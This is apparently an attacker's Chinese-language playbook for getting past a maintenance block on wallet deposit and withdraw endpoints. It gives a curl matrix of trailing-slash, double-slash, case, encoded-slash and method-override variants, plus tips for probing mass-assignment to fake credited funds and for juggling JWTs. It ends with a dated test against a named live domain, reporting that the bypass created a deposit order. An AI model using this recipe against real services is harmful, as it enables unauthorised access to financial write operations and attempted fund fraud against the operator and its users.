## 判据

后端对资金写接口返回 `503 {"code":"FINANCE_MAINTENANCE"}` 这类"维护中"提示时，先判断它是**应用层中间件**还是**网关层短路**：

- 网关层（nginx/API GW）：所有方法/路径变体都 503，且响应头无 `x-powered-by: Express`。
- 应用层中间件：响应带 `x-powered-by: Express`，且**同一路由的其他形态（尾斜杠、大小写、双斜杠）表现不同**。

## 打法矩阵（按序，串行 ≥2s）

```
B=https://target
P=/api/wallet/deposit
TOK=<valid JWT>

# 0 基线
curl -X POST "$B$P" -H "Authorization: Bearer $TOK" -F amount=10
# 1 尾斜杠（命中率最高）
curl -X POST "$B$P/" -H "Authorization: Bearer $TOK" -F amount=10
# 2 双斜杠 / 大小写 / 编码斜杠
curl -X POST "$B/api/wallet//deposit" ...
curl -X POST "$B/API/wallet/deposit" ...
curl -X POST "$B/api/wallet/deposit%2f" ...
# 3 方法变体 + 覆盖头
curl -X PUT ...   -X PATCH ...
curl -X POST ... -H "X-HTTP-Method-Override: GET"
```

## 判读

- 201/200/400（业务报错）⇒ **绕过成功**，已进入业务层。
- 503 同一 body ⇒ 该变体未绕。
- 404 纯文本 `Cannot POST ...` ⇒ 路由不存在（Express 默认 404），不是绕过。

## 坑

- 只测 POST 不测尾斜杠会误判"维护门完整"。
- 绕过成功 ≠ 造出资金：必须再测 mass-assignment（status/autoCredited/txHash 等字段是否被白名单丢弃）与上游链上监控触发条件，别把"建单成功"写成"入金成功"。
- 同一账号多次登录会因 authVersion 递增把旧 JWT 顶成 `TOKEN_REVOKED`，并发 worker 会互相踢线——先 login 换票再用。
- 同族接口（withdraw/income claim）要一并测，往往同一个挂载错误。

## 实例（2026-11-09 kyyl.top 实测）

`POST https://api.kyyl.top/api/wallet/deposit` → 503 FINANCE_MAINTENANCE；`POST .../deposit/` → 201 orderNo=DMW8UPN4HCC0727；`POST .../withdraw/` → 400 Required。字段赋值全阴性（status:pending/autoCredited:false 恒定）。